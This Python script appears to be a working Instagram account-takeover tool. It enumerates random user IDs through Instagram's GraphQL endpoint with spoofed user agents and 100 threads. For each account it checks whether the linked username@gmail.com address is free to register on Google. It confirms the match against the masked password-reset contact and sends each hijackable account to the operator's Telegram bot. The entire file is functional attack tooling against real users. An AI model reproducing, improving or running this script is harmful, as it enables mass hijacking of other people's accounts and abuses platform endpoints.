import os, requests, re, sys, time as time_module, json, uuid, hashlib, random, string, threading, base64
from requests import get
from user_agent import generate_user_agent
from time import time as get_time
from hashlib import md5
from random import randrange, choice
from requests import post as pp
from user_agent import generate_user_agent as gg
from random import choice as cc
from random import randrange as rr
from cfonts import render
import httpx

hits = 0
checked = 0
bads_instgram = 0
bads_email = 0
RESET = '\033[0m'
YELLOW = '\033[93m'
RED = '\033[91m'
GREEN = '\033[92m'
CYAN = '\033[96m'
C1 = "\033[1;97;40m"

YOSEIF_CHARS = 'azertyuiopmlkjhgfdsqwxcvbn'
user_cache = {}
selected_year_range = None
selected_year_val = None
found_usernames = set()

def clear_screen():
    os.system('clear' if os.name == 'posix' else 'cls')

def show_logo():
    clear_screen()
    print('━' * 60)
    logo = render('Z7', font='block', colors=['yellow', 'red'], align='center', background='black', space=True)
    print(logo)
    print('━' * 60)
    print(f'''
    ╔══════════════════════════════════════════════════╗
    ║       {YELLOW}⚡ #Z7 - Z7 Tools  ⚡{C1}        ║
    ║   {CYAN}Developer  : @zead31{C1}                          ║
    ║   {CYAN}Channel    : @SS_3Z3{C1}                  ║
    ║   {CYAN}Version    : V2 {C1}                          ║
    ╚══════════════════════════════════════════════════╝
    ''')

show_logo()
ID = input(f' {CYAN}[{YELLOW}1{CYAN}]{C1}  Enter Chat ID  : {YELLOW}')
token = input(f' {CYAN}[{YELLOW}2{CYAN}]{C1}  Enter Token    : {YELLOW}')

def generate_android_ua():
    devices = [
        ("samsung", "SM-G973F", "beyond1", "exynos9820"),
        ("samsung", "SM-A536B", "a53x", "s5e8825"),
        ("samsung", "SM-S918B", "dm1q", "kalama"),
        ("Google", "Pixel 6", "raven", "gs101"),
        ("Google", "Pixel 7", "panther", "gs201"),
        ("Xiaomi", "M2102J20SG", "ares", "mt6893"),
        ("OnePlus", "ONEPLUS A6003", "OnePlus6", "sdm845"),
        ("OPPO", "CPH2371", "OP4F1F", "mt6893"),
    ]
    d = random.choice(devices)
    v = random.choice(["11", "12", "13", "14"])
    api = {"11": "30", "12": "31", "13": "33", "14": "34"}[v]
    dpi = random.choice(["420", "480"])
    height = random.choice(["2280", "2340", "2400"])
    ig = f"{random.randint(300,350)}.0.0.{random.randint(10,40)}.{random.randint(80,150)}"
    return f"Instagram {ig} Android ({api}/{v}; {dpi}dpi; 1080x{height}; {d[0]}; {d[1]}; {d[2]}; {d[3]}; en_US; {random.randint(300000000,400000000)})"

def check_instagram_email(email):
    try:
        android_ua = generate_android_ua()
        response = httpx.post(
            "https://i.instagram.com/api/v1/users/check_email/",
            data=f"email={email}",
            headers={
                'User-Agent': android_ua,
                'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
            },
            timeout=10
        )
        if 'email_is_taken' in response.text:
            return "good_instagram"
        return "bad_instagram"
    except:
        return "error"

def get_reset_info(username):
    try:
        android_ua = generate_android_ua()
        ig_did = str(uuid.uuid4()).upper()
        mid = base64.b64encode(uuid.uuid4().bytes).decode()[:32]
        headers = {
            "User-Agent": android_ua,
            "Accept": "*/*",
            "Accept-Language": "en-US,en;q=0.9",
            "Accept-Encoding": "gzip, deflate, br",
            "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
            "Connection": "keep-alive",
            "x-ig-app-id": "567067343352427",
            "x-ig-device-id": ig_did,
            "x-ig-connection-type": "WIFI",
            "x-ig-capabilities": "3brTvw==",
            "x-csrftoken": "missing",
            "x-fb-http-engine": "Liger",
            "Origin": "https://www.instagram.com",
            "Referer": "https://instagram.com/accounts/password/reset/",
            "Cookie": f"ig_did={ig_did}; mid={mid}; csrftoken=missing",
        }
        r = httpx.post(
            "https://www.instagram.com/api/v1/web/accounts/account_recovery_send_ajax/",
            headers=headers,
            data={"email_or_username": username},
            timeout=20
        ).text
        data = json.loads(r)
        if "contact_point" in data:
            return data["contact_point"]
        return 'N/A'
    except:
        return 'N/A'

def tll():
    try:
        n1 = ''.join(cc(YOSEIF_CHARS) for i in range(rr(6, 9)))
        n2 = ''.join(cc(YOSEIF_CHARS) for i in range(rr(3, 9)))
        host = ''.join(cc(YOSEIF_CHARS) for i in range(rr(15, 30)))
        he3 = {
            "accept": "*/*",
            "content-type": "application/x-www-form-urlencoded;charset=UTF-8",
            "google-accounts-xsrf": "1",
            "sec-ch-ua-mobile": "?1",
            "sec-ch-ua-platform": "\"Android\"",
            'user-agent': str(gg()),
        }
        res1 = requests.get('https://accounts.google.com/signin/v2/usernamerecovery?flowName=GlifWebSignIn&flowEntry=ServiceLogin&hl=en-GB', headers=he3, timeout=10)
        tok = re.search(r'data-initial-setup-data="%.@.null,null,null,null,null,null,null,null,null,&quot;(.*?)&quot;,null,null,null,&quot;(.*?)&', res1.text).group(2)
        cookies = {'__Host-GAPS': host}
        headers = {
            'authority': 'accounts.google.com',
            'accept': '*/*',
            'content-type': 'application/x-www-form-urlencoded;charset=UTF-8',
            'google-accounts-xsrf': '1',
            'origin': 'https://accounts.google.com',
            'user-agent': gg(),
        }
        data = {
            'f.req': '["' + tok + '","' + n1 + '","' + n2 + '","' + n1 + '","' + n2 + '",0,0,null,null,"web-glif-signup",0,null,1,[],1]',
            'deviceinfo': '[null,null,null,null,null,"NL",null,null,null,"GlifWebSignIn",null,[],null,null,null,null,2,null,0,1,"",null,null,2,2]',
        }
        response = pp('https://accounts.google.com/_/signup/validatepersonaldetails', cookies=cookies, headers=headers, data=data, timeout=10)
        tl = str(response.text).split('",null,"')[1].split('"')[0]
        host = response.cookies.get_dict()['__Host-GAPS']
        try: os.remove('yoseif_tl.txt')
        except: pass
        with open('yoseif_tl.txt', 'a') as f:
            f.write(tl + '//' + host + '\n')
    except:
        pass

tll()

def check_gmail(email):
    if '@' in email: email = str(email).split('@')[0]
    for attempt in range(3):
        try:
            try:
                o = open('yoseif_tl.txt', 'r').read().splitlines()[0]
            except:
                tll()
                o = open('yoseif_tl.txt', 'r').read().splitlines()[0]
            tl, host = o.split('//')
            cookies = {'__Host-GAPS': host}
            headers = {
                'authority': 'accounts.google.com',
                'accept': '*/*',
                'accept-language': 'en-US,en;q=0.9',
                'content-type': 'application/x-www-form-urlencoded;charset=UTF-8',
                'google-accounts-xsrf': '1',
                'origin': 'https://accounts.google.com',
                'user-agent': gg(),
            }
            params = {'TL': tl}
            data = 'continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&ddm=0&flowEntry=SignUp&service=mail&theme=mn&f.req=%5B%22TL%3A' + tl + '%22%2C%22' + email + '%22%2C0%2C0%2C1%2Cnull%2C0%2C5167%5D&azt=AFoagUUtRlvV928oS9O7F6eeI4dCO2r1ig%3A1712322460888&cookiesDisabled=false&deviceinfo=%5Bnull%2Cnull%2Cnull%2Cnull%2Cnull%2C%22NL%22%2Cnull%2Cnull%2Cnull%2C%22GlifWebSignIn%22%2Cnull%2C%5B%5D%2Cnull%2Cnull%2Cnull%2Cnull%2C2%2Cnull%2C0%2C1%2C%22%22%2Cnull%2Cnull%2C2%2C2%5D&gmscoreversion=undefined&flowName=GlifWebSignIn&'
            response = pp('https://accounts.google.com/_/signup/usernameavailability', params=params, cookies=cookies, headers=headers, data=data, timeout=10)
            if '"gf.uar",1' in str(response.text):
                return 'good'
            elif '"er",null,null,null,null,400' in str(response.text):
                tll()
                continue
            else:
                return 'bad'
        except:
            tll()
    return 'bad'

def is_smart_match(username, reset_info):
    if not reset_info or reset_info == 'N/A':
        return True
    try:
        if '@' in reset_info:
            reset_part = reset_info.split('@')[0]
        else:
            reset_part = reset_info
        clean = reset_part.replace('*', '').replace('•', '').replace('…', '').replace('.', '')
        if len(clean) < 1 or len(username) < 1:
            return True
        first_match = clean[0].lower() == username[0].lower()
        last_match = clean[-1].lower() == username[-1].lower() if len(clean) >= 2 else True
        return first_match and last_match
    except:
        return True

def get_reg_year_from_id(user_id):
    try:
        id_int = int(user_id)
        if id_int < 18957417: return 2010
        elif id_int < 210468786: return 2011
        elif id_int < 390438486: return 2012
        elif id_int < 1479010000: return 2013
        elif id_int < 1700000000: return 2014
        elif id_int < 3313668786: return 2015
        elif id_int < 5398785217: return 2016
        elif id_int < 7497939245: return 2017
        elif id_int < 11254029834: return 2018
        elif id_int < 21254029834: return 2019
        elif id_int < 50289297647: return 2020
        elif id_int < 57464707082: return 2021
        elif id_int < 63313426938: return 2022
        elif id_int < 900000000000: return 2023
        else: return 2024
    except:
        return 'N/A'

def send_hit(username, domain, reset_email, reg_year, followers, posts):
    global hits
    hits += 1
    msg = f"""⚡ #Z7 HIT ⚡
━━━━━━━━━━━━━━━
👤 @{username}
📧 {username}@{domain}
📅 Year: {reg_year}
👥 Followers: {followers}
📝 Posts: {posts}
🔑 Reset: {reset_email}
━━━━━━━━━━━━━━━
🔗 instagram.com/{username}
👨‍💻 @zead31
Ch : @SS_3Z3"""
    try:
        with open('Z7_Hits.txt', 'a', encoding='utf-8') as f:
            f.write(f"@{username} | {reg_year} | {reset_email}\n")
    except: pass
    try:
        requests.post(f"https://api.telegram.org/bot{token}/sendMessage",
                      json={'chat_id': ID, 'text': msg}, timeout=10)
    except: pass
    print(f"{GREEN}[HIT]{RESET} @{username} | Year: {reg_year} | Followers: {followers}")

def Xtr_x(email, user_data=None):
    global bads_email
    try:
        gmail_result = check_gmail(email)
        if gmail_result == 'good':
            username, domain = email.split('@')
            reset_email = get_reset_info(username)

            if not is_smart_match(username, reset_email):
                bads_email += 1
                return

            followers = 0
            posts = 0
            reg_year = 'N/A'
            if user_data:
                followers = user_data.get('follower_count', 0)
                posts = user_data.get('media_count', 0)
                uid = str(user_data.get('id', user_data.get('pk', '')))
                reg_year = get_reg_year_from_id(uid)

            send_hit(username, domain, reset_email, reg_year, followers, posts)
        else:
            bads_email += 1
    except:
        bads_email += 1

def check(email, user_data=None):
    global bads_instgram, checked
    checked += 1
    try:
        result = check_instagram_email(email)
        if result == "good_instagram":
            Xtr_x(email, user_data)
        else:
            bads_instgram += 1
    except:
        bads_instgram += 1

def SOFIYAN_RANDOM():
    while True:
        try:
            rnd = str(random.randint(150, 999))
            user_agent_str = (
                "Instagram 311.0.0.32.118 Android ("
                + random.choice(["23/6.0", "24/7.0", "25/7.1.1", "26/8.0", "27/8.1", "28/9.0"])
                + "; " + str(random.randint(100, 1300)) + "dpi; "
                + str(random.randint(200, 2000)) + "x" + str(random.randint(200, 2000)) + "; "
                + random.choice(["SAMSUNG", "HUAWEI", "LGE/lge", "HTC", "ASUS", "ZTE", "ONEPLUS", "XIAOMI", "OPPO", "VIVO"])
                + "; SM-T" + rnd + "; SM-T" + rnd
                + "; qcom; en_US; 545986" + str(random.randint(111, 999)) + ")"
            )

            if selected_year_range:
                start_id, end_id = selected_year_range
                Id = str(randrange(start_id, end_id))
            else:
                Id = str(randrange(2500000000, 8597939245))

            lsd = ''.join(random.choices(string.ascii_letters + string.digits, k=32))

            headers = {
                'accept': '*/*',
                'accept-language': 'en,en-US;q=0.9',
                'content-type': 'application/x-www-form-urlencoded',
                'dnt': '1',
                'origin': 'https://www.instagram.com',
                'priority': 'u=1, i',
                'referer': 'https://www.instagram.com/cristiano/following/',
                'user-agent': user_agent_str,
                'x-fb-friendly-name': 'PolarisUserHoverCardContentV2Query',
                'x-fb-lsd': lsd,
            }
            data = {
                'lsd': lsd,
                'fb_api_caller_class': 'RelayModern',
                'fb_api_req_friendly_name': 'PolarisUserHoverCardContentV2Query',
                'variables': '{"userID":"' + Id + '","username":"cristiano"}',
                'server_timestamps': 'true',
                'doc_id': '7717269488336001',
            }

            response = requests.post('https://www.instagram.com/api/graphql', headers=headers, data=data, timeout=10)

            try:
                resp_json = response.json()
            except:
                continue

            user_data = resp_json.get('data', {}).get('user', {})
            if not user_data:
                continue

            username = user_data.get('username', '')
            if not username or username in found_usernames:
                continue

            if '_' in username or len(username) < 8:
                continue

            found_usernames.add(username)
            user_cache[username] = user_data
            email = username + '@gmail.com'
            check(email, user_data)

        except:
            continue

def stats_loop():
    while True:
        clear_screen()
        show_logo()
        year_info = f"{CYAN}{selected_year_val}" if selected_year_val else "ALL"
        tt = f"""
 ╔════════════════════════════════════╗
 ║  {YELLOW}⚡ #Z7 - LIVE STATS ⚡{C1}        ║
 ╠════════════════════════════════════╣
 ║  🎯 Hits           : {GREEN}{hits}{C1}
 ║  🔍 Checked        : {CYAN}{checked}{C1}
 ║  ❌ Bad Email      : {RED}{bads_email}{C1}
 ║  🚫 Bad Instagram  : {YELLOW}{bads_instgram}{C1}
 ║  📅 Year Target    : {year_info}{C1}
 ╠════════════════════════════════════╣
 ║  👨‍💻 @zead31 | ⛓️ @SS_3Z3   ║
 ╚════════════════════════════════════╝
"""
        print(tt)
        time_module.sleep(3)

def show_year_menu():
    global selected_year_range, selected_year_val
    clear_screen()
    show_logo()
    print(f'''
    ╔══════════════════════════════════════════════════╗
    ║           {YELLOW}📅 YEAR SELECTION 📅{C1}                    ║
    ╠══════════════════════════════════════════════════╣
    ║  {CYAN}[1]{C1}  2010           {CYAN}[2]{C1}  2011               ║
    ║  {CYAN}[3]{C1}  2012           {CYAN}[4]{C1}  2013               ║
    ║  {CYAN}[5]{C1}  2014           {CYAN}[6]{C1}  2015               ║
    ║  {CYAN}[7]{C1}  2016           {CYAN}[8]{C1}  2017               ║
    ║  {CYAN}[9]{C1}  2018           {CYAN}[10]{C1} 2019               ║
    ║  {CYAN}[11]{C1} 2020           {CYAN}[12]{C1} 2021               ║
    ║  {CYAN}[13]{C1} 2022           {CYAN}[14]{C1} 2023               ║
    ║  {RED}[0]{C1}  ALL YEARS                                 ║
    ╚══════════════════════════════════════════════════╝
    ''')
    c = input(f' {CYAN}•{C1} Select Year {CYAN}:{YELLOW} ').strip()
    year_map = {
        '0':  None,
        '1':  (1, 18957417, 2010),
        '2':  (18957417, 210468786, 2011),
        '3':  (210468786, 269736186, 2012),
        '4':  (390438486, 495999999, 2013),
        '5':  (1479010000, 1679010000, 2014),
        '6':  (1700000000, 2400000000, 2015),
        '7':  (3313668786, 3713668786, 2016),
        '8':  (5398785217, 5999785217, 2017),
        '9':  (7497939245, 8597939245, 2018),
        '10': (11254029834, 21254029834, 2019),
        '11': (21254029834, 50289297647, 2020),
        '12': (50289297647, 57464707082, 2021),
        '13': (57464707082, 63313426938, 2022),
        '14': (63313426938, 900000000000, 2023),
    }
    if c in year_map:
        v = year_map[c]
        if v is None:
            selected_year_range = None
            selected_year_val = None
        else:
            selected_year_range = (v[0], v[1])
            selected_year_val = v[2]
        return True
    return False

def main():
    if show_year_menu():
        print(f"{GREEN}[+] Starting Scanner...{RESET}")
        time_module.sleep(1)
        threading.Thread(target=stats_loop, daemon=True).start()
        for _ in range(100):
            threading.Thread(target=SOFIYAN_RANDOM, daemon=True).start()
        while True:
            time_module.sleep(10)

if __name__ == '__main__':
    try:
        main()
    except KeyboardInterrupt:
        sys.exit()
